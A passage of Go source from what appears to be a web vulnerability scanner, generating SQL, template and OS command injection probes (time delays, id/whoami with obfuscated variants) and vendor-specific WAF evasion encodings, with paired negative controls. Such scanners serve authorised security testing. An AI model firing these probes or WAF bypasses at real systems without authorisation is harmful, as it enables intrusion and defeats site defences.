		out = append(out,
			sqliTime(p, "generic_sleep", `' AND SLEEP(5)-- -`, "timing_generic"),
			sqliTime(p, "generic_sleep_numeric", ` AND SLEEP(5)`, "timing_generic"),
			sqliTime(p, "generic_pg_sleep", `'; SELECT pg_sleep(10)-- -`, "timing_postgres"),
			sqliTime(p, "generic_pg_sleep_numeric", ` AND (SELECT 1 FROM (SELECT pg_sleep(10))a)=1`, "timing_postgres"),
			sqliTime(p, "generic_pg_sleep_concat", `'||(SELECT pg_sleep(10))-- -`, "timing_postgres_concat"),
			sqliTime(p, "generic_waitfor", `'; WAITFOR DELAY '0:0:5'-- -`, "timing_mssql"),
		)
		if lang != "" {
			out = append(out, sqliTime(p, "generic_benchmark", `' AND BENCHMARK(2000000,SHA1('akca'))-- -`, "timing_mysql_benchmark"))
		}
	}
	return out
}

func sqliTime(p reflection.ReflectionProfile, variant, value, signal string) Payload {
	pl := sqliPayload(p, variant, value, signal, 78, 3)
	pl.NoiseLevel = "high"
	pl.VerificationStrategy = "timing_differential"
	pl.SelectionReason = "database fingerprint supports time-based blind SQLi"
	return pl
}

// ---------------------------------------------------------------------------
// SSTI (template engine aware)
// ---------------------------------------------------------------------------

func sstiPayloads(p reflection.ReflectionProfile, tech TechHints) []Payload {
	fw := strings.ToLower(tech.Framework)
	lang := strings.ToLower(tech.BackendLanguage)
	var out []Payload

	addEngine := func(variant, value, signal string, prio int) {
		out = append(out, sstiPayload(p, variant, value, signal, prio, 2))
	}

	switch {
	case strings.Contains(fw, "django") || strings.Contains(fw, "jinja") || strings.Contains(fw, "flask"):
		addEngine("jinja2", `{{11*13}}`, "ssti_eval_jinja", 74)
		addEngine("jinja2_parenthesized", `{{(17*19)}}`, "ssti_eval_jinja", 70)
		addEngine("jinja2_str_multiply", `{{7*'7'}}`, "ssti_eval_jinja", 68)
		addEngine("jinja2_statement", `{% print 23*29 %}`, "ssti_eval_jinja", 66)
	case strings.Contains(fw, "mako"):
		addEngine("mako", `${17*19}`, "ssti_eval_mako", 74)
		addEngine("mako_scriptlet", `<% x=23*29 %>${x}`, "ssti_eval_mako", 70)
	case strings.Contains(fw, "tornado") || strings.Contains(fw, "pebble"):
		addEngine("tornado_pebble", `{{17*19}}`, "ssti_eval_template", 74)
		addEngine("tornado_pebble_set", `{% set x=23*29 %}{{x}}`, "ssti_eval_template", 70)
	case strings.Contains(fw, "twig") || strings.Contains(fw, "symfony"):
		addEngine("twig", `{{17*19}}`, "ssti_eval_twig", 74)
		addEngine("twig_parenthesized", `{{(23*29)}}`, "ssti_eval_twig", 69)
		addEngine("twig_filter", `{{11|dump}}`, "ssti_eval_twig", 65)
	case strings.Contains(fw, "freemarker"):
		addEngine("freemarker", `${17*19}`, "ssti_eval_freemarker", 74)
		addEngine("freemarker_assign", `<#assign x=23*29>${x}`, "ssti_eval_freemarker", 68)
	case strings.Contains(fw, "velocity"):
		addEngine("velocity", `#set($x=11*13)$x`, "ssti_eval_velocity", 72)
	case strings.Contains(fw, "spring") || strings.Contains(fw, "thymeleaf"):
		addEngine("spel", `${11*13}`, "ssti_eval_spel", 72)
		addEngine("thymeleaf", `[[${11*11}]]`, "ssti_eval_thymeleaf", 70)
		addEngine("thymeleaf_expr", `[(13*17)]`, "ssti_eval_thymeleaf", 68)
	case strings.Contains(fw, "smarty"):
		addEngine("smarty", `{11*13}`, "ssti_eval_smarty", 72)
		addEngine("smarty_math", `{math equation="x*y" x=11 y=13}`, "ssti_eval_smarty", 68)
	case strings.Contains(fw, "handlebars") || strings.Contains(fw, "express") || strings.Contains(lang, "node") || strings.Contains(lang, "javascript"):
		addEngine("handlebars", `{{#with "s" as |x|}}{{/with}}`, "ssti_handlebars", 60)
		addEngine("erb_like", `<%= 11*13 %>`, "ssti_eval_erb", 66)
		addEngine("pug_jade", `#{17*19}`, "ssti_eval_pug", 68)
		addEngine("nunjucks", `{{range(11,13)}}`, "ssti_eval_nunjucks", 62)
	case strings.Contains(fw, "rails") || strings.Contains(lang, "ruby"):
		addEngine("erb", `<%= 11*13 %>`, "ssti_eval_erb", 72)
		addEngine("slim", `#{12*12}`, "ssti_eval_slim", 64)
	case strings.Contains(fw, "razor") || strings.Contains(lang, "asp") || strings.Contains(lang, ".net"):
		addEngine("razor", `@(11*13)`, "ssti_eval_razor", 72)
	default:
		// Unknown engine: uncommon math products reduce false positives vs 7*7=49.
		addEngine("jinja2", `{{133*97}}`, "ssti_eval_jinja", 70)
		addEngine("freemarker", `${149*83}`, "ssti_eval_freemarker", 68)
		addEngine("erb_like", `<%= 151*89 %>`, "ssti_eval_erb", 64)
		addEngine("go_template", `{{printf "%d" 12901}}`, "ssti_eval_go", 65)
	}
	return out
}

// ---------------------------------------------------------------------------
// Command injection (OS / language aware)
// ---------------------------------------------------------------------------

func cmdPayloads(p reflection.ReflectionProfile, tech TechHints) []Payload {
	var out []Payload
	add := func(variant, value, signal string, prio int) {
		out = append(out, cmdPayload(p, variant, value, signal, prio, 2))
	}

	if isWindowsTech(tech) {
		add("win_amp_dir", `& dir`, "command_output_win", 65)
		add("win_amp_whoami", `& whoami`, "command_output_win_whoami", 63)
		add("win_pipe_whoami", `| whoami`, "command_output_win_whoami", 60)
		add("win_or_whoami", `|| whoami`, "command_output_win_whoami", 59)
		add("win_for_ping", `& ping -n 5 127.0.0.1`, "timing_win", 56)
		add("win_powershell_sleep", `& powershell -c "Start-Sleep -s 5"`, "timing_win", 55)
		add("win_obfuscated_cmd", `& c""o""m""p""s""p""e""c`, "command_output_win", 54)
		add("win_var_concat", `& set a=who&& set b=ami&& call %a%%b%`, "command_output_win_whoami", 52)
	} else {
		add("unix_semicolon_id", `;id`, "command_output", 64)
		add("unix_pipe_id", `|id`, "command_output_pipe", 62)
		add("unix_or_id", `|| id`, "command_output", 61)
		add("unix_subshell_id", `$(id)`, "command_output_subshell", 60)
		add("unix_backtick_id", "`id`", "command_output_backtick", 58)
		add("unix_and_id", `&& id`, "command_output_and", 56)
		add("unix_space_ifs_id", `;id${IFS}`, "command_output", 55)
		add("unix_newline_id", "%0aid", "command_output_newline", 54)
		add("unix_obfuscated_id", `;w'h'o'a'm'i`, "command_output", 53)
		add("unix_var_id", `;who$@ami`, "command_output", 52)
		add("unix_b64_id", `;sh<<<"aWQ="`, "command_output", 50)
		out = append(out,
			cmdTime(p, "unix_sleep", `;sleep 5`, "timing_unix"),
			cmdTime(p, "unix_sleep_pipe", `| sleep 5`, "timing_unix"),
			cmdTime(p, "unix_sleep_and", `&& sleep 5`, "timing_unix"),
		)
	}
	return out
}

func cmdTime(p reflection.ReflectionProfile, variant, value, signal string) Payload {
	pl := cmdPayload(p, variant, value, signal, 52, 3)
	pl.NoiseLevel = "high"
	pl.VerificationStrategy = "timing_differential"
	pl.SelectionReason = "shell metachar time-delay probe for command injection"
	return pl
}

func isWindowsTech(tech TechHints) bool {
	t := strings.ToLower(tech.BackendLanguage + " " + tech.Framework)
	return strings.Contains(t, "asp.net") || strings.Contains(t, "iis") ||
		strings.Contains(t, ".net") || strings.Contains(t, "windows")
}

// ---------------------------------------------------------------------------
// WAF evasion variants
// ---------------------------------------------------------------------------

// wafEvasionVariants produces WAF-adapted clones of offensive payloads using the
// detected vendor's preferred encodings/transforms and generates corresponding
// negative controls with identical encoding to prevent false positives.
func wafEvasionVariants(in Input, base []Payload) []Payload {
	if !in.WAF.AllowEvasion {
		return nil
	}
	vendor := strings.TrimSpace(in.WAF.Vendor)
	if vendor == "" && !in.WAF.CautiousModeRecommended {
		return nil
	}
	if vendor == "" {
		vendor = "generic"
	}
	var out []Payload
	for _, p := range base {
		if p.IsControl || p.IsNegativeControl || p.WAFAdapted {
			continue
		}
		if p.Family != "xss" && p.Family != "sqli" && p.Family != "ssti" && p.Family != "command_injection" &&
			p.Family != "ssrf" && p.Family != "lfi" && p.Family != "xxe" && p.Family != "nosql" {
			continue
		}
		variants := wafVariantsForPayload(p.Value, p.Family, vendor, in.Profile.Context)
		if technique := tomographyURLTechnique(in.WAF, in.Profile.ParameterLocation); technique != "" && !containsWAFVariantTechnique(variants, technique) {
			variants = append([]wafVariant{{value: applyWAFTechnique(p.Value, technique), enc: technique}}, variants...)
		}
		variants = prioritizeWAFVariants(variants, in.WAF, in.Profile.ParameterLocation)
		adaptedCount := 0
		for _, variant := range variants {
			if avoidWAFTechnique(in.WAF, variant.enc) {
				continue
			}
			variant.value, variant.enc = adjustWAFForTransport(p.Value, variant.value, variant.enc, in.Profile.ParameterLocation)
			jsonWire := variant.enc == "json_unicode" && (in.Profile.ParameterLocation == "json" || in.Profile.ParameterLocation == "graphql" || in.Profile.ParameterLocation == "websocket")
			if !jsonWire && (variant.value == p.Value || variant.value == "") {
				continue
			}
			v := p
			v.Value = variant.value
			if jsonWire {
				v.Value = p.Value
				v.WireEncoding = "json_unicode"
			}
			v.Encoding = variant.enc
			v.WAFAdapted = true
			v.Priority = clampPriority(v.Priority + 5)
			v.WAFVendor = vendor
			v.Technique = TechniqueWAFMutation
			v.Mutations = append(append([]MutationSpec{}, p.Mutations...), MutationSpec{Layer: "waf", Technique: variant.enc})
			v.Variant = p.Variant + "_waf_" + sanitizeVendor(vendor) + "_" + variant.enc
			v.SelectionReason = p.SelectionReason + "; WAF bypass for " + vendor + " (" + variant.enc + ")"
			v.SemanticKey = semanticKey(v)
			// Generate paired mutated negative control to ensure WAF bypass is verified
			// against backend acceptance rather than unparsed garbage input.
			if negControl, ok := wafNegativeControlFor(v, in.Profile); ok {
				out = append(out, v, normalizePayload(negControl, in.Profile))
				adaptedCount++
				if in.WAF.MaxVariants > 0 && adaptedCount >= in.WAF.MaxVariants {
					break
				}
			}
		}
	}
	return out
}

func wafNegativeControlFor(adapted Payload, profile reflection.ReflectionProfile) (Payload, bool) {
	benignValue := "akca_neg_test"
	switch adapted.Family {
	case "sqli", "nosql":
		benignValue = "' AND '1'='2"
	case "xss":
		benignValue = "<!--akca_benign-->"
	case "ssti":
		benignValue = "{{0}}"
	case "command_injection":
		benignValue = ";echo akca"
	default:
		benignValue = "akca_control_safe"
	}
	encVal := applyWAFTechnique(benignValue, adapted.Encoding)
	if encVal == "" {
		return Payload{}, false
	}
	encVal, _ = adjustWAFForTransport(benignValue, encVal, adapted.Encoding, profile.ParameterLocation)
	if adapted.WireEncoding == "json_unicode" {
		encVal = benignValue
	}
	if encVal == "" {
		return Payload{}, false
	}
	return Payload{
		Value:                encVal,
		VulnClass:            adapted.VulnClass,
		Variant:              adapted.Variant + "_neg_control",
		Family:               adapted.Family,
		ExpectedSignal:       "no_reflection",
		Encoding:             adapted.Encoding,
		WireEncoding:         adapted.WireEncoding,
		Priority:             adapted.Priority - 5,
		NoiseLevel:           "low",
		BudgetCost:           1,
		VerificationStrategy: "negative_control",
		SelectionReason:      "mutated negative control for " + adapted.Variant,
		RequiredContext:      adapted.RequiredContext,
		RiskLevel:            "safe",
		IsNegativeControl:    true,
		WAFAdapted:           true,
		WAFVendor:            adapted.WAFVendor,
		ControlFor:           adapted.SemanticKey,
		SemanticKey:          adapted.SemanticKey + "|neg_control",
		Technique:            TechniqueWAFMutation,
		ProbeRole:            ProbeRoleNegative,
	}, true
}

type wafVariant struct {
	value string
	enc   string
}

func wafVariantsForPayload(value, family, vendor string, ctx reflection.ContextType) []wafVariant {
	v := strings.ToLower(vendor)
	var out []wafVariant
	add := func(val, enc string) {
		if val != "" && val != value {
			out = append(out, wafVariant{value: val, enc: enc})
		}
	}
	switch family {
	case "sqli", "nosql":
		add(applyWAFTechnique(value, "comment_case"), "comment_case")
		add(applyWAFTechnique(value, "selective_url"), "selective_url")
		add(applyWAFTechnique(value, "url"), "url")
		add(applyWAFTechnique(value, "double_url"), "double_url")
		add(applyWAFTechnique(value, "unicode_url"), "unicode_url")
		add(applyWAFTechnique(value, "unicode_nfkc"), "unicode_nfkc")
		if strings.Contains(v, "modsecurity") || strings.Contains(v, "aws") {
			add(applyWAFTechnique(value, "hex"), "hex")
		}
	case "command_injection":
		if strings.Contains(value, " ") && !looksLikeWindowsCommand(value) {
			add(applyWAFTechnique(value, "ifs_substitution"), "ifs_substitution")
		}
		add(applyWAFTechnique(value, "selective_url"), "selective_url")
		add(applyWAFTechnique(value, "url"), "url")
		add(applyWAFTechnique(value, "double_url"), "double_url")
	case "xss", "ssti":
		// Context-aware mutations:
		// In JSON context, HTML entities break JSON parser syntax; use Unicode escapes instead.
		// In HTML attribute context, HTML entities and URL encodings are ideal.
		switch ctx {
		case reflection.ContextJSON:
			add(applyWAFTechnique(value, "unicode"), "unicode")
			add(applyWAFTechnique(value, "json_unicode"), "json_unicode")
			add(applyWAFTechnique(value, "url"), "url")
		case reflection.ContextJavaScript:
			add(applyWAFTechnique(value, "unicode"), "unicode")
			add(applyWAFTechnique(value, "js_hex_escape"), "js_hex_escape")
			add(applyWAFTechnique(value, "unicode_url"), "unicode_url")
		default:
			add(applyWAFTechnique(value, "unicode_nfkc"), "unicode_nfkc")
			switch {
			case strings.Contains(v, "cloudflare") || strings.Contains(v, "imperva"):
				add(applyWAFTechnique(value, "unicode"), "unicode")
				add(applyWAFTechnique(value, "unicode_url"), "unicode_url")
			case strings.Contains(v, "akamai"):
				add(applyWAFTechnique(value, "html_entity"), "html_entity")
				add(applyWAFTechnique(value, "hex_html_entity"), "hex_html_entity")
			default:
				add(applyWAFTechnique(value, "html_entity"), "html_entity")
				add(applyWAFTechnique(value, "hex_html_entity"), "hex_html_entity")
				add(applyWAFTechnique(value, "url"), "url")
			}
		}
	case "ssrf", "lfi":
		add(applyWAFTechnique(value, "url"), "url")
		add(applyWAFTechnique(value, "double_url"), "double_url")
	case "xxe":
		add(applyWAFTechnique(value, "html_entity"), "html_entity")
	}
	return out
}

// applyWAFTechnique is the single source of truth for compound and primitive
// transformations. Offensive payloads and their paired negative controls must
// pass through exactly the same transformation path.
func applyWAFTechnique(value, technique string) string {
	technique = strings.ToLower(strings.TrimSpace(technique))
	switch technique {
	case "comment_case":
		return commentCaseSQL(value)
	case "ifs_substitution":
		return strings.ReplaceAll(value, " ", "${IFS}")
	case "unicode_url":
		return wafintel.EncodingCascade(value, "unicode", "url")
	default:
		if depth, ok := urlDepthFromTechnique(technique); ok {
			return urlEncodeLayers(value, depth)
		}
		return wafintel.ApplyEncoding(value, technique)
	}
}

// RuntimeWAFVariantSets applies each selected WAF technique to every related
// value as an atomic set. This keeps differential semantics intact: a boolean
// true/false pair or timing delay/zero control can never receive mismatched
// encodings. The raw set is intentionally not returned; callers keep it as the
// first attempt and append these WAF-adapted alternatives.
func RuntimeWAFVariantSets(values []string, family string, ctx reflection.ContextType, location string, waf WAFHints, limit int) []WAFVariantSet {
	if len(values) == 0 || !waf.AllowEvasion {
		return nil
	}
	vendor := strings.TrimSpace(waf.Vendor)
	if vendor == "" && !waf.CautiousModeRecommended {
		return nil
	}
	if vendor == "" {
		vendor = "generic"
	}

	available := wafVariantsForPayload(values[0], family, vendor, ctx)
	tomographyTechnique := tomographyURLTechnique(waf, location)
	if tomographyTechnique != "" && !containsWAFVariantTechnique(available, tomographyTechnique) {
		available = append([]wafVariant{{value: applyWAFTechnique(values[0], tomographyTechnique), enc: tomographyTechnique}}, available...)
	}
	techniques := make([]string, 0, len(available))
	seenTechnique := map[string]struct{}{}
	for _, variant := range available {
		technique := strings.ToLower(strings.TrimSpace(variant.enc))
		if technique == "" {
			continue
		}
		if _, exists := seenTechnique[technique]; exists {
			continue
		}
		seenTechnique[technique] = struct{}{}
		techniques = append(techniques, technique)
	}
	preferredRank := make(map[string]int, len(waf.PreferredTechniques))
	for index, technique := range waf.PreferredTechniques {
		technique = strings.ToLower(strings.TrimSpace(technique))
		if technique == "" {
			continue
		}
		if _, exists := preferredRank[technique]; !exists {
			preferredRank[technique] = index
		}
	}
	sort.SliceStable(techniques, func(i, j int) bool {
		if techniques[i] == tomographyTechnique || techniques[j] == tomographyTechnique {
			return techniques[i] == tomographyTechnique
		}
		iRank, iPreferred := preferredRank[techniques[i]]
		jRank, jPreferred := preferredRank[techniques[j]]
		if iPreferred != jPreferred {
			return iPreferred
		}
		return iPreferred && iRank < jRank
	})

	out := make([]WAFVariantSet, 0, len(techniques))
	seenSet := map[string]struct{}{}
	for _, technique := range techniques {
		if avoidWAFTechnique(waf, technique) {
			continue
		}
		transformed := make([]string, 0, len(values))
		valid := true
		for _, value := range values {
			encoded := applyWAFTechnique(value, technique)
			encoded, _ = adjustWAFForTransport(value, encoded, technique, location)
			if encoded == "" || encoded == value {
				valid = false
				break
			}
			transformed = append(transformed, encoded)
		}
		if !valid {
			continue
		}
		key := technique + "\x00" + strings.Join(transformed, "\x00")
		if _, exists := seenSet[key]; exists {
			continue
		}
		seenSet[key] = struct{}{}
		out = append(out, WAFVariantSet{Values: transformed, Encoding: technique, Vendor: vendor})
		if limit > 0 && len(out) >= limit {
			break
		}
		if waf.MaxVariants > 0 && len(out) >= waf.MaxVariants {
			break
		}
	}
	return out
}

func adjustWAFForTransport(original, transformed, encoding, location string) (string, string) {
	location = strings.ToLower(strings.TrimSpace(location))
	transportEncodes := location == "" || location == "query" || location == "form" ||
		location == "body" || location == "post" || location == "path"
	if !transportEncodes {
		return transformed, encoding
	}
	// Query/form/path builders already apply one URL-encoding layer. Emitting a
	// pre-encoded "url" clone would actually become double-encoded, while the
	// ordinary raw payload already receives the desired single layer.
	switch encoding {
	case "url":
		return "", ""
	case "double_url":
		return wafintel.ApplyEncoding(original, "url"), "double_url"
	case "unicode_url":
		return wafintel.ApplyEncoding(original, "unicode"), "unicode_url"
	case "selective_url":
		// Query/form/path builders URL-encode on the wire; keeping original
		// prevents %27 -> %2527 double encoding on transport.
		return original, encoding
	default:
		if depth, ok := urlDepthFromTechnique(encoding); ok {
			if transportEncodes {
				depth--
			}
			if depth <= 0 {
				return original, encoding
			}
			return urlEncodeLayers(original, depth), encoding
		}
		return transformed, encoding
	}
}

func tomographyURLTechnique(waf WAFHints, location string) string {
	location = strings.ToLower(strings.TrimSpace(location))
	if !waf.QueryURLDecodeObserved || waf.QueryURLDecodeConflict || (location != "" && location != "query") || waf.QueryURLDecodeDepth < 2 {
		return ""
	}
	if waf.QueryURLDecodeDepth == 2 {
		return "double_url"
	}
	return "url_depth_" + strconv.Itoa(waf.QueryURLDecodeDepth)
}

func containsWAFVariantTechnique(variants []wafVariant, technique string) bool {
	for _, variant := range variants {
		if strings.EqualFold(strings.TrimSpace(variant.enc), technique) {
			return true
		}
	}
	return false
}

func urlDepthFromTechnique(technique string) (int, bool) {
	const prefix = "url_depth_"
	technique = strings.ToLower(strings.TrimSpace(technique))
	if !strings.HasPrefix(technique, prefix) {
		return 0, false
	}
	depth, err := strconv.Atoi(strings.TrimPrefix(technique, prefix))
	return depth, err == nil && depth > 0
}

func urlEncodeLayers(value string, depth int) string {
	for i := 0; i < depth; i++ {
		value = wafintel.ApplyEncoding(value, "url")
	}
	return value
}

func deterministicCaseMix(value string) string {
	var b strings.Builder
	b.Grow(len(value))
	upper := true
	for _, r := range value {
		if r >= 'a' && r <= 'z' {
			if upper {
				r -= 'a' - 'A'
			}
			upper = !upper
		} else if r >= 'A' && r <= 'Z' {
			if !upper {
				r += 'a' - 'A'
			}
			upper = !upper
		}
		b.WriteRune(r)
	}
	return b.String()
}

func looksLikeWindowsCommand(value string) bool {
	lower := strings.ToLower(strings.TrimSpace(value))
	return strings.Contains(lower, "cmd /") || strings.Contains(lower, "ping -n") ||
		strings.Contains(lower, "set /a") || strings.Contains(lower, " set ") ||
		strings.Contains(lower, "%comspec%") || strings.Contains(lower, "call %") ||
		strings.Contains(lower, "powershell") ||
		strings.HasPrefix(lower, "& dir") || strings.HasPrefix(lower, "& set") ||
		strings.HasPrefix(lower, "& whoami") || strings.HasPrefix(lower, "| whoami") ||
		strings.HasPrefix(lower, "|| whoami") || strings.HasPrefix(lower, "& c\"\"")
}

// transformForWAF returns a vendor/family-appropriate, transport-safe evasion of
// the payload along with a short encoding label.
func transformForWAF(value, family, vendor string) (string, string) {
	variants := wafVariantsForPayload(value, family, vendor, reflection.ContextUnknown)
	if len(variants) == 0 {
		return "", ""
	}
	return variants[0].value, variants[0].enc
}

func commentSplit(s string) string {
	return strings.ReplaceAll(s, " ", "/**/")
}

func sanitizeVendor(v string) string {
	return strings.ReplaceAll(strings.ToLower(strings.TrimSpace(v)), " ", "_")
}

// ---------------------------------------------------------------------------
// Payload constructors
// ---------------------------------------------------------------------------

func xssPayload(p reflection.ReflectionProfile, variant, value, signal string, priority, cost int) Payload {
	return Payload{
		Value: value, VulnClass: "xss", Variant: variant, Family: "xss",
		ExpectedSignal: signal, Encoding: "none", Priority: priority, NoiseLevel: "medium",
		BudgetCost: cost, VerificationStrategy: "reflection_context_verify",
		SelectionReason: "reflection in " + string(p.Context) + " context",
		RequiredContext: string(p.Context), RiskLevel: "active",
	}
}

func sqliPayload(p reflection.ReflectionProfile, variant, value, signal string, priority, cost int) Payload {
	return Payload{
		Value: value, VulnClass: "sqli", Variant: variant, Family: "sqli",
		ExpectedSignal: signal, Encoding: "none", Priority: priority, NoiseLevel: "medium",
		BudgetCost: cost, VerificationStrategy: "differential_true_false",
		SelectionReason: "database hint or reflection context for sqli",
		RequiredContext: string(p.Context), RiskLevel: "active",
	}
}

func sstiPayload(p reflection.ReflectionProfile, variant, value, signal string, priority, cost int) Payload {
	return Payload{
		Value: value, VulnClass: "ssti", Variant: variant, Family: "ssti",
		ExpectedSignal: signal, Encoding: "none", Priority: priority, NoiseLevel: "medium",
		BudgetCost: cost, VerificationStrategy: "template_eval_compare",
		SelectionReason: "framework hint supports template injection",
		RequiredContext: string(p.Context), RiskLevel: "active",
	}
}

func cmdPayload(p reflection.ReflectionProfile, variant, value, signal string, priority, cost int) Payload {
	return Payload{
		Value: value, VulnClass: "command_injection", Variant: variant, Family: "command_injection",
		ExpectedSignal: signal, Encoding: "none", Priority: priority, NoiseLevel: "high",
		BudgetCost: cost, VerificationStrategy: "output_diff",
		SelectionReason: "shell metachar probe for command injection",
		RequiredContext: string(p.Context), RiskLevel: "active",
	}
}

// ---------------------------------------------------------------------------
// Family gating (technology aware)
// ---------------------------------------------------------------------------

// techUnknown reports whether fingerprinting failed to identify the backend
// stack. This is extremely common in practice (CDN/WAF in front, minimal
// response headers, SPA front-ends). When the stack is unknown we must NOT skip
// injection families — doing so silently disabled SQLi/SSTI/command-injection
// testing on most real-world targets. We test broadly and let response signals
// (SQL errors, template evaluation, timing) decide.
func techUnknown(in Input) bool {
	return strings.TrimSpace(in.Tech.Database) == "" &&
		strings.TrimSpace(in.Tech.BackendLanguage) == "" &&
		strings.TrimSpace(in.Tech.Framework) == ""
}

func shouldIncludeSQLi(in Input) bool {
	// A technology fingerprint can rank database-specific payloads, but it
	// cannot prove that a request parameter never reaches SQL. Go, Node and
	// other services routinely call relational databases. Treating a
	// non-database fingerprint as an exclusion silently removed error,
	// boolean and time-based SQLi coverage from otherwise valid parameters.
	// The strict SQLi verifier, not a technology guess, is the false-positive
	// boundary.
	return true
}

func shouldIncludeSSTI(in Input) bool {
	return true
}

func shouldIncludeCmdInj(in Input) bool {
	return true
}

func skippedFamilies(in Input, candidates []Payload) []SkipFamily {
	present := map[string]bool{}
	for _, c := range candidates {
		present[c.Family] = true
	}
	var skipped []SkipFamily
	if !present["sqli"] {
		skipped = append(skipped, SkipFamily{Family: "sqli", Reason: skipSQLiReason(in)})
	}
	if !present["ssti"] {
		skipped = append(skipped, SkipFamily{Family: "ssti", Reason: skipSSTIReason(in)})
	}
	if !present["xss"] && in.Profile.ReflectionKind != reflection.ReflectionRemoved {
		skipped = append(skipped, SkipFamily{Family: "xss", Reason: "no injectable reflection context detected"})
	}
	if !present["command_injection"] {
		skipped = append(skipped, SkipFamily{Family: "command_injection", Reason: "no shell metachar availability or backend hint"})
	}
	return skipped
}

func skipSQLiReason(in Input) string {
	if in.Profile.ReflectionKind == reflection.ReflectionRemoved {
		return "parameter reflection removed"
	}
	return "no database or backend hint for SQLi"
}

func skipSSTIReason(in Input) string {
	return "framework fingerprint does not suggest template engine"
}

func applyProfileCompatibility(payloads []Payload, profile reflection.ReflectionProfile) []Payload {
	blocked := normalizedTokens(profile.BlockedChars)
	out := make([]Payload, 0, len(payloads))
	for _, p := range payloads {
		if strings.TrimSpace(p.Value) == "" {
			continue
		}
		if p.IsControl || p.IsNegativeControl || len(blocked) == 0 {
			out = append(out, p)
			continue
		}
		// HTML output escaping (e.g. ' -> &#39; or " -> &quot;) reflects HTML
		// context filtering and does not neutralize SQLi, SSTI, NoSQLi, or shell
		// payloads executed server-side. Still enforce HTML angle-bracket filters
		// and XSS character restrictions accurately.
		relevantBlocked := blocked
		if p.Family != "xss" {
			relevantBlocked = angleBracketTokens(blocked)
		}
		if len(relevantBlocked) == 0 || !containsBlockedToken(p.Value, relevantBlocked) {
			out = append(out, p)
		}
	}
	return out
}

func angleBracketTokens(blocked []string) []string {
	var out []string
	for _, tok := range blocked {
		if tok == "<" || tok == ">" {
			out = append(out, tok)
		}
	}
	return out
}

func normalizedTokens(items []string) []string {
	seen := map[string]struct{}{}
	out := make([]string, 0, len(items))
	for _, item := range items {
		item = strings.TrimSpace(item)
		if item == "" {
			continue
		}
		if _, ok := seen[item]; ok {
			continue
		}
		seen[item] = struct{}{}
		out = append(out, item)
	}
	return out
}

func containsBlockedToken(value string, blocked []string) bool {
	for _, token := range blocked {
		if strings.Contains(value, token) {
			return true
		}
	}
	return false
}

func compatibilitySkips(before, after []Payload, profile reflection.ReflectionProfile) []SkipFamily {
	if len(profile.BlockedChars) == 0 {
		return nil
	}
	return missingFamilySkips(before, after, "all payload shapes require characters removed by the target")
}

func learningSkips(before, after []Payload, learn LearningProfile) []SkipFamily {
	if len(learn.Blocked) == 0 {
		return nil
	}
	return missingFamilySkips(before, after, "family disabled by endpoint learning profile")
}

func missingFamilySkips(before, after []Payload, reason string) []SkipFamily {
	had := map[string]bool{}
	has := map[string]bool{}
	for _, p := range before {
		if p.Family != "" && p.Family != "control" {
			had[p.Family] = true
		}
	}
	for _, p := range after {
		if p.Family != "" && p.Family != "control" {
			has[p.Family] = true
		}
	}
	var out []SkipFamily
	for family := range had {
		if !has[family] {
			out = append(out, SkipFamily{Family: family, Reason: reason})
		}
	}
	sort.Slice(out, func(i, j int) bool { return out[i].Family < out[j].Family })
	return out
}

func appendUniqueSkips(base []SkipFamily, extra ...SkipFamily) []SkipFamily {
	seen := map[string]struct{}{}
	for _, skip := range base {
		seen[skip.Family+"\x00"+skip.Reason] = struct{}{}
	}
	for _, skip := range extra {
		key := skip.Family + "\x00" + skip.Reason
		if skip.Family == "" || skip.Reason == "" {
			continue
		}
		if _, ok := seen[key]; ok {
			continue
		}
		seen[key] = struct{}{}
		base = append(base, skip)
	}
	return base
}

func applyLearning(payloads []Payload, learn LearningProfile) []Payload {
	blocked := normalizedSet(learn.Blocked)
	noisy := normalizedSet(learn.Noisy)
	falsePositive := normalizedSet(learn.FalsePositive)
	worked := normalizedSet(learn.Worked)
	out := make([]Payload, 0, len(payloads))
	for _, p := range payloads {
		family := strings.ToLower(p.Family)
		key := strings.ToLower(p.SemanticKey)
		legacyKey := strings.ToLower(legacySemanticKey(p))
		if !p.IsControl && !p.IsNegativeControl &&
			(blocked[key] || blocked[legacyKey] || (!p.WAFAdapted && blocked[family])) {
			continue
		}
		if noisy[family] || noisy[key] || noisy[legacyKey] {
			p.Priority -= 12
			p.SelectionReason += "; deprioritized by noisy history"
		}
		// A family-level false positive must not permanently disable the entire
		// vulnerability class. Exact semantic keys are suppressed; family-level
		// history is strongly deprioritized but remains available for deep scans.
		if falsePositive[key] || falsePositive[legacyKey] {
			continue
		}
		if falsePositive[family] {
			p.Priority -= 20
			p.SelectionReason += "; deprioritized by false-positive history"
		}
		if worked[family] || worked[key] || worked[legacyKey] {
			p.Priority += 10
			p.SelectionReason += "; boosted by prior success"
		}
		p.Priority = clampPriority(p.Priority)
		out = append(out, p)
	}
	return out
}

func semanticDedupe(payloads []Payload) []Payload {
	seen := map[string]struct{}{}
	wireSeen := map[string]struct{}{}
	var out []Payload
	for _, p := range payloads {
		if _, ok := seen[p.SemanticKey]; ok {
			continue
		}
		wireKey := requestDedupeKey(p)
		if _, ok := wireSeen[wireKey]; ok {
			continue
		}
		seen[p.SemanticKey] = struct{}{}
		wireSeen[wireKey] = struct{}{}
		out = append(out, p)
	}
	return out
}

func requestDedupeKey(p Payload) string {
	return strings.Join([]string{
		strings.ToLower(strings.TrimSpace(p.Family)),
		strings.ToLower(strings.TrimSpace(p.VulnClass)),
		p.Value,
		strings.ToLower(strings.TrimSpace(p.Encoding)),
		strings.ToLower(strings.TrimSpace(p.WAFVendor)),
		string(p.ProbeRole), p.ControlFor, p.PairID,
		p.WireEncoding,
	}, "|")
}

func semanticKey(p Payload) string {
	effect := strings.Join([]string{
		strings.ToLower(p.VulnClass),
		strings.ToLower(p.Family),
		strings.ToLower(p.ExpectedSignal),
		strings.ToLower(p.VerificationStrategy),
		strings.ToLower(p.Encoding),
		p.WireEncoding,
		shortPayloadHash(p.Value),
	}, ":")
	if p.IsControl || p.IsNegativeControl {
		effect = "control:" + strings.ToLower(p.Variant) + ":" + shortPayloadHash(p.Value) + ":" + p.ControlFor
	}
	return effect
}

func legacySemanticKey(p Payload) string {
	if p.IsControl || p.IsNegativeControl {
		return "control:" + p.Variant
	}
	return p.VulnClass + ":" + p.Family + ":" + p.ExpectedSignal
}

func shortPayloadHash(value string) string {
	sum := sha256.Sum256([]byte(value))
	return fmt.Sprintf("%x", sum[:8])
}

func normalizedSet(items []string) map[string]bool {
	out := make(map[string]bool, len(items))
	for _, item := range items {
		item = strings.ToLower(strings.TrimSpace(item))
		if item != "" {
			out[item] = true
